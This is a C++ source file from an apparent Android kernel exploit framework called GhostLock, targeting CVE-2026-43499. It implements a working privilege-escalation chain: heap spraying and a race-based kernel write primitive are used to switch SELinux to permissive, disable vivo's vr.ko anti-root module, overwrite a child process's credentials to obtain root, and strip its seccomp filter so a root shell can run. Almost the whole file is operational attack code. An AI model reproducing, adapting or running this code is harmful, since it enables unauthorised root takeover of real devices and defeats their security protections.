/*
 * GhostLock — cve_2026_43499 backend procedure (Batch 4, D1=B).
 *
 * The setup stage, the W1-W3 step sequence and the shared write/retry
 * primitives moved out of the retired ExploitProcedure. The middleware policy
 * is a template parameter: route hooks are direct static calls on `Middleware`
 * (Batch 4 review P1-B), so the catalogued middleware each instantiate their
 * own backend code. The body is otherwise unchanged: same statements, same
 * order, same log text.
 */

#include "session/backend/cve_2026_43499_backend.hpp"

#include "attack/ops.hpp"
#include "bootimg/extract.h"
#include "bootimg/physmap.h"
#include "common.h"
#include "kernel/target.h"
#include "kernelsnitch/utils.h"
#include "profile/macros.h"
#include "race/threads.hpp"
#include "route/route_api.hpp"
#include "route/route_middleware.hpp"
#include "route/route_policy.hpp"
#include "session/handoff_probe.hpp"
#include "session/victim_process.hpp"
#include "support/decls.hpp"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"

#include <unistd.h>

#include <array>
#include <cstdint>
#include <cstdlib>
#include <optional>
#include <string>
#include <string_view>
#include <utility>
#include <vector>

namespace ghostlock::session::backend {
    namespace {
        /* Shared write/retry sequence. */
        template <class M>
        Status retry_write_stage(
            ExploitSession &session,
            const char *stage,
            uintptr_t target,
            int32_t mode,
            uint32_t attempts,
            useconds_t settle_usec,
            write_stage_verify_fn verify,
            void *context,
            int32_t leaf) {

            /* no attempt can move a target that is wrong by construction, and the
             * stage belongs in the log with the address rather than the route */
            if (!attack::in_direct_map(target)) {
                pr_warning("%s: target 0x%016zx is outside the direct map, not attempting\n", stage, target);
                return false;
            }

            const auto request = memory::WriteRequest::make(target, static_cast<memory::WriteMode>(mode), leaf != 0);

            for (uint32_t attempt = 1; attempt <= attempts; attempt++) {
                pr_info("%s attempt %u/%u\n", stage, attempt, attempts);

                /* the previous attempt's write can land after its verify read; check
                 * before paying for another heap spray */
                if (attempt > 1 && verify(context)) {
                    return true;
                }
                if (attempt == 1) {
                    attack::slab_drain();
                }
                if (static_cast<memory::WriteMode>(mode) == memory::WriteMode::Credential) {
                    if (!M::w2_fast_repair_prebuild(session)) return false;
                }
                Status routed = Cve2026_43499Policy::template attack_write<M>(session, request, stage);
                if (!routed) {
                    support::discard_prebuilt_page();
                    pr_warning("%s attempt %u route failed; backing off\n", stage, attempt);
                    usleep(100000);
                    continue;
                }
                if (static_cast<memory::WriteMode>(mode) == memory::WriteMode::Credential) {
                    if (!M::w2_fast_repair_activate(session)) return false;
                }
                if (settle_usec) usleep(settle_usec);
                if (verify(context)) return true;
                usleep(50000);
            }
            /* the last write can land after its verify read */
            return verify(context) != 0;
        }

        /* W3 chain retry: park the previous rooted child on its command pipe so the
         * late-load stage can still start a root shell from it. */
        void park_retry_child(ExploitSession &session, VictimChain &chain,
                              const uint32_t round, const uint32_t chain_rounds) {
            victim::VictimContext &pipes = session.victim;
            pr_warning("W3 chain retry %u/%u: parking rooted child\n",
                       round, chain_rounds);
            if (chain.child_alive && pipes.child() > 0) {
                write(pipes.cmd_write.get(), "P", 1);
                usleep(50000);
                session.parked_victim = pipes.release_child();
                session.parked_victim_cmd = std::move(pipes.cmd_write);
            } else {
                pipes.cmd_write.reset();
            }
            pipes.uid_read.reset();
            chain.child_alive = 1;
            chain.seccomp_ok = 0;
        }

        /* /proc/modules probe (cached): is vivo's vr.ko (or a vr_* module)
         * loaded? Unreadable /proc/modules assumes loaded. Shared by the W1c
         * global disarm and the W2b per-task tag clear. */
        int32_t vr_module_loaded(ExploitSession &session) {
            /* App-level kill switch (关闭 vr.ko 绕过): short-circuits the
             * probe so W1c/W2b never run, whatever /proc/modules reports. */
            if (session.vr_guard_disabled) {
                return 0;
            }
            static int32_t vr_needed = -1;
            if (vr_needed >= 0) {
                return vr_needed;
            }
            vr_needed = 1; /* /proc/modules unreadable: assume loaded */
            if (FILE *m = fopen("/proc/modules", "r")) {
                auto close_modules = ghostlock::support::make_scope_exit(
                    [m]() noexcept { fclose(m); });
                std::array<char, 256> mod{};
                vr_needed = 0;
                while (fgets(mod.data(), static_cast<int32_t>(mod.size()), m)) {
                    const std::string_view line(mod.data());
                    /* strncasecmp(mod, "vr", 2): a case-insensitive prefix,
                     * then the module-name separator. */
                    const bool vr_prefix =
                            line.size() >= 2 &&
                            (line[0] == 'v' || line[0] == 'V') &&
                            (line[1] == 'r' || line[1] == 'R');
                    if (vr_prefix && line.size() > 2 &&
                        (line[2] == ' ' || line[2] == '_')) {
                        vr_needed = 1;
                        break;
                    }
                }
                pr_info("vr.ko %s\n", vr_needed
                        ? "loaded"
                        : "not loaded");
            }
            return vr_needed;
        }

        /* The boot images the runtime fallbacks read, in priority order: the
         * app stages its picks under GHOSTLOCK_HOME (= its files dir), and the
         * raw partitions serve a root shell running the standalone binary.
         * Unreadable entries are skipped, so the fallback simply stays off in
         * an environment without either. */
        std::vector<std::string> staged_image_candidates(const char *file_name) {
            std::vector<std::string> paths;
            if (const char *home = std::getenv("GHOSTLOCK_HOME")) {
                paths.emplace_back(std::string(home) + "/" + file_name);
            }
            paths.emplace_back(std::string("/dev/block/by-name/") + file_name + "_a");
            paths.emplace_back(std::string("/dev/block/by-name/") + file_name);
            return paths;
        }

        /* Runtime W1c anchor (cached): the profile's offset.sys_exit_tp_funcs
         * wins; otherwise the embedded kallsyms + BTF of a staged boot.img
         * supplies the same image offset. Cached per process so a chain retry
         * never re-parses the image. */
        uint64_t sys_exit_tp_funcs_image_cached() {
            static const uint64_t cached = []() -> uint64_t {
                if (ghostlock::profile::sys_exit_tp_funcs_present()) {
                    return ghostlock::profile::sys_exit_tp_funcs_image();
                }
                for (const std::string &path : staged_image_candidates("boot.img")) {
                    auto data = ghostlock::bootimg::load_boot_image(path.c_str());
                    if (!data.has_value()) {
                        continue;
                    }
                    auto offset = ghostlock::bootimg::recover_sys_exit_tp_funcs_image(
                        std::span<const std::uint8_t>(*data));
                    if (offset.has_value()) {
                        pr_success("W1c: sys_exit_tp_funcs=0x%llx recovered from %s "
                                   "(kallsyms+BTF)\n",
                                   static_cast<unsigned long long>(*offset),
                                   path.c_str());
                        return *offset;
                    }
                    pr_warning("W1c: boot image %s parsed but no sys_exit funcs "
                               "(%s)\n",
                               path.c_str(),
                               ghostlock::bootimg::error_name(offset.error()));
                }
                return 0;
            }();
            return cached;
        }

        /* Runtime W2b tag offsets (cached): profile values win, then the
         * vr.ko module inside a staged vendor_boot.img. Returns 0s when
         * neither source knows, and the caller keeps its family defaults. */
        struct VrTagOffsets {
            uint32_t tag_a;
            uint32_t tag_b;
            bool probed;
        };
        VrTagOffsets vr_tag_offsets_cached() {
            static const VrTagOffsets cached = []() -> VrTagOffsets {
                const uint32_t profile_a = ghostlock::profile::vr_tag_a_off();
                const uint32_t profile_b = ghostlock::profile::vr_tag_b_off();
                if (profile_a != 0 && profile_b != 0) {
                    return VrTagOffsets{profile_a, profile_b, false};
                }
                for (const std::string &path : staged_image_candidates("vendor_boot.img")) {
                    auto data = ghostlock::bootimg::load_boot_image(path.c_str());
                    if (!data.has_value()) {
                        continue;
                    }
                    const ghostlock::bootimg::VrKoProbeResult probe =
                        ghostlock::bootimg::probe_vrko_from_vendor_boot(
                            std::span<const std::uint8_t>(*data));
                    if (!probe.valid) {
                        pr_warning("VR: vendor_boot %s present but no vr.ko tags: %s\n",
                                   path.c_str(), probe.error_msg.c_str());
                        continue;
                    }
                    pr_success("VR: vr.ko tags recovered from %s: tag_a=0x%llx tag_b=0x%llx (%s)\n",
                               path.c_str(),
                               static_cast<unsigned long long>(probe.tag_a_offset),
                               static_cast<unsigned long long>(probe.tag_b_offset),
                               probe.module_path.c_str());
                    /* The profile value (when set) still wins per field: the
                     * extractor derived it from the same image at parse time
                     * and the user may have overridden it by hand. */
                    return VrTagOffsets{
                        profile_a != 0 ? profile_a
                                       : static_cast<uint32_t>(probe.tag_a_offset),
                        profile_b != 0 ? profile_b
                                       : static_cast<uint32_t>(probe.tag_b_offset),
                        true};
                }
                return VrTagOffsets{profile_a, profile_b, false};
            }();
            return cached;
        }

        /* Stage W1c: globally disarm vr.ko's sys_exit tracepoint probe (Neo11
         * root.c "Option B", adapted to this write primitive). Zeroing
         * __tracepoint_sys_exit->funcs returns the tracepoint to its
         * never-registered state (DEFINE_TRACE_FN initializes .funcs = NULL
         * and both dispatch paths guard the NULL before the probe loop), so
         * the kill-on-syscall-exit probe stops firing for every task —
         * including tasks forked after this stage, which the per-task W2b
         * detag below cannot cover and which is what otherwise takes ksud
         * and the shells it spawns down. One literal-zero leaf write (leaf=1:
         * {pc=target-8,0,0} single-write layout, same class as the W2b tag
         * writes; never the W1 page-value layout, which would plant a page
         * pointer into the field). Field absent or write missed only degrades
         * to the per-task bypass. Runs once, before any task holds euid 0. */
        template <class M>
        void w1c_neutralize_vr(ExploitSession &session) {
            if (!vr_module_loaded(session)) {
                return;
            }
            const uint64_t image_offset = sys_exit_tp_funcs_image_cached();
            if (image_offset == 0) {
                pr_warning("W1c: no offset.sys_exit_tp_funcs (profile, staged "
                           "boot.img and boot partition all failed); "
                           "vr global disarm skipped (per-task tag clear only)\n");
                return;
            }
            const memory::WriteRequest request = memory::WriteRequest::make(
                session.addresses.data_alias(image_offset),
                memory::WriteMode::Zero, 1);
            if (Cve2026_43499Policy::template attack_write<M>(
                    session, request, "W1c: vr sys_exit")) {
                pr_success("vr.ko sys_exit tracepoint disarmed (funcs = NULL)\n");
            } else {
                pr_warning("W1c write missed; relying on the per-task tag clear\n");
            }
        }

        /* Spawn one victim, clear the vivo tag (when built) and write the credential.
         * Retry means the perf leak missed and the chain should respawn. */
        template <class M>
        VictimRound w2(ExploitSession &session, VictimChain &chain,
                       victim::w2_stage_context &w2_context,
                       uintptr_t &child_task) {
            victim::VictimContext &pipes = session.victim;
            int32_t &child_alive = chain.child_alive;

            const auto spawned = victim::spawn_victim(pipes);
            if (!spawned) {
                pr_warning("fork failed\n");
                return VictimRound::Failed;
            }
            child_task = spawned->task;
            attack::timer_mark("perf_find_task done");

            if (!child_task) {
                /* nothing rooted yet; safe to kill and burn a round */
                pr_warning("perf leak did not reproduce; retrying next round\n");
                const pid_t unrooted = pipes.release_child();
                if (unrooted > 0) {
                    kill(-unrooted, SIGKILL);
                    waitpid(unrooted, nullptr, 0);
                }

                child_alive = 0;
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                return VictimRound::Retry;
            }

            pr_info("child_pid=%d child_task=0x%016zx\n", pipes.child(), child_task);
            /* ------------------------------------------------------------------
         * vivo vr.ko anti-root per-task bypass (ported from root.c)
         * ------------------------------------------------------------------
         * Always compiled: the /proc/modules probe below decides at runtime
         * whether the writes run. The tag-B offset is overridable at build time
         * (profile/macros.h), not gated by a define.
         *
         * vr.ko tags every app-origin task at fork/clone time. When the task
         * later holds euid 0, the sys_exit tracepoint probe kills it. We must
         * strip the tag BEFORE W2 verify runs the child's getuid().
         *
         * This exploit primitive is 64-bit granular, so:
         *   – task+0x00 (thread_info.flags) covers tag A at +0x06 and also
         *     clears the syscall-tracepoint bit (0x400). This takes the task
         *     off the sys_exit slow-path immediately.
         *   – tag B is at +0x2c. We align down to 8 bytes (0x28) and zero the
         *     whole word. VERIFY ON-DEVICE that zeroing bytes 0x28-0x2f is
         *     safe on your 6.1.145 kernel; if not, comment out the tagB write.
         * ------------------------------------------------------------------ */
            support::run_state::enter("w2b");
            {
                const int32_t vr_needed = vr_module_loaded(session);

                int32_t vr_ok = 1;
                if (vr_needed) {
                    /* Resolution order per field: profile (extractor probe at
                     * parse time, or a hand override) > the vr.ko module inside
                     * a staged vendor_boot.img (probed here, cached) > the
                     * measured family constants. */
                    const VrTagOffsets tags = vr_tag_offsets_cached();
                    const uint32_t tag_a = tags.tag_a;
                    const uint32_t tag_b = tags.tag_b != 0 ? tags.tag_b : VR_TAG_B_OFF;

                    /* 1) Clear thread_info.flags word (covers tag A when it
                     * lives inside the first 8 bytes + the tracepoint bit). */
                    const memory::WriteRequest flags_request = memory::WriteRequest::make(
                        child_task + kernel::TASK_THREAD_INFO_FLAGS_OFF, memory::WriteMode::Zero, 1);
                    vr_ok &= Cve2026_43499Policy::template attack_write<M>(session, flags_request, "VR: flags+tagA");

                    /* 1b) A profile tag A outside the flags word needs its own
                     * aligned clear (no measured family has one yet; the
                     * probe makes future layouts survivable). */
                    if (vr_ok && tag_a >= 8) {
                        const uintptr_t taga_align = (child_task + tag_a) & ~7ULL;
                        const memory::WriteRequest taga_request = memory::WriteRequest::make(
                            taga_align, memory::WriteMode::Zero, 1);
                        vr_ok &= Cve2026_43499Policy::template attack_write<M>(session, taga_request, "VR: tagA");
                    }

                    /* 2) Clear tag B (64-bit aligned down). Belt-and-suspenders. */
                    if (vr_ok) {
                        uintptr_t tagb_align = (child_task + tag_b) & ~7ULL;
                        const memory::WriteRequest tagb_request =
                                memory::WriteRequest::make(tagb_align, memory::WriteMode::Zero, 1);
                        vr_ok &= Cve2026_43499Policy::template attack_write<M>(session, tagb_request, "VR: tagB");
                    }

                    if (vr_ok) {
                        pr_success("VR.ko per-task tags cleared\n");
                    } else {
                        pr_warning("VR.ko tag clear failed; child may be killed during W2 verify\n");
                    }
                }
            }
            support::run_state::complete("w2b");

            /* W3-0 leaf direction probe, relocated BEFORE the credential write:
 * the child is still unprivileged here, so a missed probe retires a
 * child that holds no root (kill + reap, same as a failed perf leak)
 * instead of parking a rooted one, and the probe's race window never
 * coexists with a rooted task's sys_exit. Only the pselect-style
 * primitive (non-exact target) needs it, and only when this process
 * actually carries a seccomp filter (the shell flow skips W3 whole).
 * The learned direction is cached in the chain and reused by every
 * later W3 round, so the probe write is paid at most once per run. */
            if constexpr (!M::w3_exact_target) {
                if (chain.leaf_dir < 0 && attack::process_has_seccomp()) {
                    support::run_state::enter("w3a");
                    victim::w3_stage_context probe_context = {
                        .pipes = pipes,
                        .leaf_to_target8 = 1,
                    };
                    const Status dir_ok = retry_write_stage<M>(
                        session, "W3-0: leaf dir", child_task + ghostlock::profile::task_comm_off(), 1, 6, 50000,
                        victim::verify_leaf_dir_stage, &probe_context, 1);
                    if (!dir_ok) {
                        pr_warning("W3 leaf direction probe failed; retiring unrooted child\n");
                        const pid_t unrooted = pipes.release_child();
                        if (unrooted > 0) {
                            kill(-unrooted, SIGKILL);
                            waitpid(unrooted, nullptr, 0);
                        }
                        child_alive = 0;
                        pipes.cmd_write.reset();
                        pipes.uid_read.reset();
                        return VictimRound::Retry;
                    }
                    chain.leaf_dir = probe_context.leaf_to_target8;
                    support::run_state::complete("w3a");
                }
            }

            support::run_state::enter("w2a");
            Status got_root = retry_write_stage<M>(
                session, "W2: cred", child_task + ghostlock::profile::task_cred_off(), 2,
                g_exploit_session.profile.w2_attempts(),
                g_exploit_session.profile.w2_settle_us(),
                victim::verify_w2_stage, &w2_context, 0);
            if (!got_root) {
                write(pipes.cmd_write.get(), "X", 1);
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                pr_warning("W2 failed after %u rounds\n",
                           g_exploit_session.profile.w2_attempts());
                waitpid(pipes.child(), nullptr, WNOHANG);
                return VictimRound::Failed;
            }
            support::run_state::complete("w2a");
            chain.ever_rooted = 1;
            /* rooted children never exit; chain failures park (P) */
            return VictimRound::Rooted;
        }

        /* Clear TIF_SECCOMP and seccomp.mode on the rooted child. Returns true when the
         * child probe reports a filter-free fork. */
        template <class M>
        bool w3(ExploitSession &session, VictimChain &chain,
                victim::w2_stage_context &w2_context,
                uintptr_t child_task) {
            victim::VictimContext &pipes = session.victim;
            int32_t &child_alive = chain.child_alive;
            int32_t &seccomp_ok = chain.seccomp_ok;

            /* W3: clear the child's seccomp filter for the independent root shell
         * (adb/shell skips). fork() re-arms TIF_SECCOMP while mode != 0, so mode
         * must be zeroed too; do both writes back-to-back with one probe
         * (real finit_module calls trip vendor root guards).
         * tcp stamps *(target) exactly, so aim straight at thread_info.flags
         * (task+0) / seccomp.mode; only the pselect fallback needs the comm
         * probe to tell [target] from [target+8]. */
            if (!attack::process_has_seccomp()) {
                pr_success("no app seccomp filter (adb/shell flow); skipping W3\n");
                seccomp_ok = 1;
                return true;
            }

            constexpr bool exact_target = M::w3_exact_target;
            victim::w3_stage_context w3_context = {
                .pipes = pipes,
                .leaf_to_target8 = !exact_target,
            };
            if (!exact_target) {
                support::run_state::enter("w3a");
                if (chain.leaf_dir >= 0) {
                    /* Learned by the probe that ran inside w2(), before the
                 * credential write; covers this round and every later one. */
                    w3_context.leaf_to_target8 = chain.leaf_dir;
                    pr_info("W3: leaf direction cached=%d (probe ran before W2)\n",
                            chain.leaf_dir);
                } else {
                    /* Defensive: the probe normally runs in w2(). If it somehow
                 * did not (e.g. a seccomp filter appeared between the stages),
                 * fall back to probing here, the pre-move behaviour. */
                    Status dir_ok = retry_write_stage<M>(
                        session, "W3-0: leaf dir", child_task + ghostlock::profile::task_comm_off(), 1, 6, 50000,
                        victim::verify_leaf_dir_stage, &w3_context, 1);
                    if (!dir_ok) {
                        /* U01/S14: upstream retires the child instead of guessing the leaf
                 * direction and blind-writing the task neighbour. Returning false
                 * hands control back to the W2/W3 chain, which parks this child and
                 * spawns a fresh one for the next round. */
                        pr_warning("W3 leaf direction probe failed; retiring child\n");
                        return false;
                    }
                    chain.leaf_dir = w3_context.leaf_to_target8;
                }
                support::run_state::complete("w3a");
            } else {
                support::run_state::complete("w3a");
            }

            uintptr_t flags_target = w3_context.leaf_to_target8
                                         ? child_task - 8
                                         : child_task + kernel::TASK_THREAD_INFO_FLAGS_OFF;
            uintptr_t mode_target = w3_context.leaf_to_target8
                                        ? child_task + ghostlock::profile::task_seccomp_off() - 8
                                        : child_task + ghostlock::profile::task_seccomp_off();

            uint32_t w3_attempts = g_exploit_session.profile.w3_attempts();
            for (uint32_t attempt = 1; attempt <= w3_attempts; attempt++) {
                /* The previous attempt's mode write can land after its verify
                 * read; check before paying for another heap spray. */
                if (attempt > 1 && victim::verify_seccomp_probe_stage(&w2_context)) {
                    seccomp_ok = 1;
                    break;
                }
                pr_info("W3: TIF_SECCOMP+mode attempt %u/%u\n", attempt, w3_attempts);
                /* Drain before every attempt, not just the first: each failed
                 * attempt leaves its sprayed pages in the slab, and a drain
                 * reclaims them so the next spray allocates fresh objects
                 * again (same reclamation the W2+W3 chain rounds pay once). */
                attack::slab_drain();
                support::run_state::enter("w3b");
                const memory::WriteRequest flags_request =
                        memory::WriteRequest::make(flags_target, memory::WriteMode::Zero, 1);
                Status routed = Cve2026_43499Policy::template attack_write<M>(session, flags_request, "W3: TIF_SECCOMP");
                if (!routed) {
                    pr_warning("W3 attempt %u route failed; backing off\n", attempt);
                    usleep(100000);
                    continue;
                }
                support::run_state::complete("w3b");
                usleep(g_exploit_session.profile.w3_settle_us());
                support::run_state::enter("w3c");
                const memory::WriteRequest mode_request =
                        memory::WriteRequest::make(mode_target, memory::WriteMode::Zero, 1);
                routed = Cve2026_43499Policy::template attack_write<M>(session, mode_request, "W3: seccomp mode");
                if (!routed) {
                    pr_warning("W3 attempt %d mode route failed; backing off\n", attempt);
                    usleep(100000);
                    continue;
                }
                support::run_state::complete("w3c");
                usleep(g_exploit_session.profile.w3_settle_us());
                int32_t st = 0;
                if (waitpid(pipes.child(), &st, WNOHANG) == pipes.child()) {
                    pr_warning("W3 lost the child (status=0x%x); chain will retry\n", st);
                    pipes.mark_child_exited();
                    child_alive = 0;
                    break;
                }
                if (victim::verify_seccomp_probe_stage(&w2_context)) {
                    seccomp_ok = 1;
                    break;
                }
                usleep(g_exploit_session.profile.w3_settle_us());
            }

            if (!seccomp_ok) {
                pr_warning("W3 seccomp clear failed; %s late-load will likely stay blocked\n",
                           config::runtime_config_snapshot().is_apatch() ? "apd" : "ksud");
                return false;
            }
            pr_success("child seccomp fully bypassed (forked workers run filter-free)\n");
            return true;
        }

        /* W1b: the non-resident multicast middleware repairs its private scratch
         * page before W2. The body stays here because it calls the shared write
         * primitive; whether it is needed is a capability of the middleware. */
        template <class M>
        bool w1_scratch_repair(ExploitSession &session) {
            if constexpr (!M::multicast) {
                return true;
            } else {
                const profile::MulticastWaiterLayout mcast = session.profile.multicast_layout();
                const uintptr_t w1_scratch_poison =
                        (session.heap.current.base) + mcast.buffer_size.value_or(0);
                if (!support::quarantine_reclaim_sockets()) {
                    pr_warning("W1 scratch page quarantine failed\n");
                    return false;
                }
                int32_t repaired = 0;
                const uint32_t repair_attempts =
                        g_exploit_session.profile.w1_scratch_repair_attempts();
                for (uint32_t repair_try = 1; repair_try <= repair_attempts; repair_try++) {
                    pr_info("W1b: private scratch repair attempt %u/%u\n",
                            repair_try, repair_attempts);
                    const memory::WriteRequest scratch_repair = memory::WriteRequest::make(
                        w1_scratch_poison, memory::WriteMode::Zero, 1);
                    if (Cve2026_43499Policy::template attack_write<M>(
                            session, scratch_repair, "W1b: private scratch repair")) {
                        repaired = 1;
                        break;
                    }
                    usleep(50000);
                }
                if (repaired) {
                    pr_success("private scratch repaired; releasing quarantine\n");
                    support::release_quarantined_reclaim_sockets();
                    return true;
                }
                pr_warning("private scratch repair failed; keeping page quarantined\n");
                return false;
            }
        }

        /* Stage: W1 SELinux plus the middleware-specific scratch / resident repair. */
        template <class M>
        StageResult w1(ExploitSession &session) {
            /* W1: disable SELinux before task discovery. untrusted_app may not be able
         * to read enforce while it is still enforcing, so attempt W1 regardless. */
            Status selinux_ok = attack::check_selinux_off();
            if (!selinux_ok) {
                if (!attack::enforce_readable()) {
                    pr_warning("SELinux enforce unreadable; assuming enforcing and running W1\n");
                }
                attack::timer_mark("pre-W1 drain");
                uint32_t w1_attempts = g_exploit_session.profile.w1_attempts();
                if constexpr (M::multicast) {
                    /* a non-resident multicast write cannot safely retry a missed W1 */
                    w1_attempts = 1;
                }
                support::run_state::enter("w1a");
                selinux_ok = retry_write_stage<M>(
                    session,
                    "W1: SELinux",
                    session.addresses.data_alias(ghostlock::profile::selinux_enforcing()),
                    1, w1_attempts,
                    g_exploit_session.profile.w1_settle_us(),
                    victim::verify_selinux_stage, nullptr, 0);

                if (!selinux_ok) {
                    pr_warning("Write 1 failed\n");
                    return StageResult::Failed;
                }
                support::run_state::complete("w1a");
                /* W1b exists solely to clear the multicast scratch page for
                 * W2/W3's follow-up writes. Permissive-only has no follow-up
                 * writes, and every repair attempt is a full heap spray +
                 * PI race -- the exact panic surface this minimal mode exists
                 * to avoid (real-device runs panicked here twice). The sprayed
                 * page belongs to the spray's own sockets and dies with the
                 * process, so skipping leaves nothing behind; a repair that
                 * used to fail here would also fail the whole run even though
                 * the flip had already landed. */
                if (config::runtime_config_snapshot().post_chain_permissive_only()) {
                    pr_success("post-chain permissive-only: scratch repair skipped "
                               "(no follow-up writes)\n");
                    support::run_state::complete("w1b");
                    attack::timer_mark("Write 1 complete");
                    return StageResult::Continue;
                }
                support::run_state::enter("w1b");
                if (!w1_scratch_repair<M>(session)) return StageResult::Failed;
                support::run_state::complete("w1b");
                attack::timer_mark("Write 1 complete");
            } else {
                pr_success("SELinux already permissive\n");
                support::run_state::complete("w1a");
                support::run_state::complete("w1b");
            }
            return StageResult::Continue;
        }
    } // namespace

    /* Stage: process setup and profile installation. */
    StageResult Cve2026_43499Policy::run_setup(ExploitSession &session,
                                               const profile::kernel_offsets &decoded,
                                               const char *debug_dir, bool force_attack) {
        session.heap.init();
        support::disable_rseq_for_thread();
        kernel::set_unbuffer();
        signal(SIGPIPE, SIG_IGN);
        kernel::set_limit();
        route::reserve_standard_io();
        if (config::runtime_config_snapshot().init() != 0) {
            pr_error("runtime configuration failed errno=%d\n", errno);
            throw FatalError{};
        }
        if (debug_dir && debug_dir[0])
            config::runtime_config_snapshot().debug_dir = debug_dir;
        if (!session.profile.loaded())
            attack::install_profile(decoded);
        /* Robustness guard: running the attack where KernelSU already owns root
         * drives the re-enforce path that panics the kernel at the first PI
         * route, and the objective is already met. Bail out cleanly instead; a
         * cold boot clears the module for a real run. The forced test skips
         * this check on purpose and relies on the root script discarding the
         * child. */
        if (!force_attack && ksu_root_owned()) {
            pr_warning("%s already has root; skipping exploit "
                "(cold boot for a clean run, or enable the forced test)\n",
                config::runtime_config_snapshot().is_apatch() ? "APatch" : "KernelSU");
            return StageResult::Done;
        }
        attack::write_root_script();

        attack::apply_iomem_cache();
        support::log_startup_context();
        support::init_p0_profile();
        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        pr_info("main thread running on cpu=%d\n", sched_getcpu());

        attack::timer_reset();
        attack::timer_mark("exploit start");
        return StageResult::Continue;
    }

    /* One route write: middleware resident fast path, else heap spray + PI race.
     * Shared statement order; the middleware policy decides the resident step. */
    template <class M>
    Status Cve2026_43499Policy::attack_write(ExploitSession &session,
                                             const memory::WriteRequest &request,
                                             const char *desc) {
        pr_info("=== %s === target=0x%016zx mode=%d leaf=%d\n", desc,
                request.target, static_cast<int32_t>(request.mode),
                !request.preserve_child);
        if (!attack::in_direct_map(request.target)) {
            pr_warning("  target is outside the direct map, not writing\n");
            return 0;
        }

        /* Both transports write *(target) := value through the erase left-only
         * relink: waiter words are {pc = value, right = 0, left = target} and
         * the node is RED so no color fixup runs. leaf=1 is the value=0 payload. */
        attack::timer_mark("  heap spray start");
        (session.heap.current.base) = support::prepare_good_kernel_page(request);
        if (!(session.heap.current.base)) {
            pr_warning("  heap spray failed\n");
            return 0;
        }

        attack::timer_mark("  heap spray done");
        Status routed = route::middleware::run_middleware_route(session, request);

        attack::timer_mark("  PI route done");
        if (!routed) {
            pr_warning("  PI route did not produce a verified write\n");
        }

        return routed;
    }

    template <class M>
    StageResult Cve2026_43499Policy::run(ExploitSession &session,
                                         const profile::kernel_offsets &decoded,
                                         const char *debug_dir, bool force_attack,
                                         VictimChain &chain) {
        switch (run_setup(session, decoded, debug_dir, force_attack)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::Continue:
                break;
        }
        switch (w1<M>(session)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::Continue:
                break;
        }
        /* Permissive-only (后利用链 minimal mode): W1 just flipped SELinux
         * permissive with the one constrained write — stop right there. No
         * vr.ko neutralizer, no victim child, no seccomp work, no handoff:
         * the run validates the write primitive against this kernel with the
         * smallest footprint, and the permissive state survives until reboot
         * (getenforce in the shell confirms it). */
        if (config::runtime_config_snapshot().post_chain_permissive_only()) {
            pr_success("post-chain permissive-only: SELinux flipped; stopping\n");
            return StageResult::Done;
        }
        support::run_state::enter("w1c");
        w1c_neutralize_vr<M>(session);
        support::run_state::complete("w1c");

        /* W2+W3 as a retryable chain: a missed W3 write or probe can kill the
         * child, so respawn and redo. */
        attack::slab_drain();
        attack::timer_mark("pre-W2 drain");
        victim::w2_stage_context w2_context = {.pipes = session.victim};
        const uint32_t chain_rounds = g_exploit_session.profile.w3_chain_rounds();
        for (uint32_t round = 1; round <= chain_rounds; round++) {
            if (round > 1) park_retry_child(session, chain, round, chain_rounds);

            uintptr_t child_task = 0;
            const VictimRound rooted = w2<M>(session, chain, w2_context, child_task);
            if (rooted == VictimRound::Failed) return StageResult::Failed;
            if (rooted == VictimRound::Retry) continue;
            if (w3<M>(session, chain, w2_context, child_task)) break;
        }
        if (!chain.seccomp_ok) {
            pr_warning("W3 seccomp bypass failed after %u chain rounds; %s late-load will likely stay blocked\n",
                       chain_rounds,
                       config::runtime_config_snapshot().is_apatch() ? "apd" : "ksud");
        }
        /* The frontend handoff step finishes the run. */
        return StageResult::Continue;
    }

    /* Explicit instantiations: the catalogued middleware policies. Callers only
     * include the header; the definitions stay in this unit. */
    template StageResult Cve2026_43499Policy::run<route::SelectPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, bool, VictimChain &);
    template StageResult Cve2026_43499Policy::run<route::TcpPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, bool, VictimChain &);
    template StageResult Cve2026_43499Policy::run<route::MulticastPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, bool, VictimChain &);

    template Status Cve2026_43499Policy::attack_write<route::SelectPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
    template Status Cve2026_43499Policy::attack_write<route::TcpPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
    template Status Cve2026_43499Policy::attack_write<route::MulticastPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
} // namespace ghostlock::session::backend
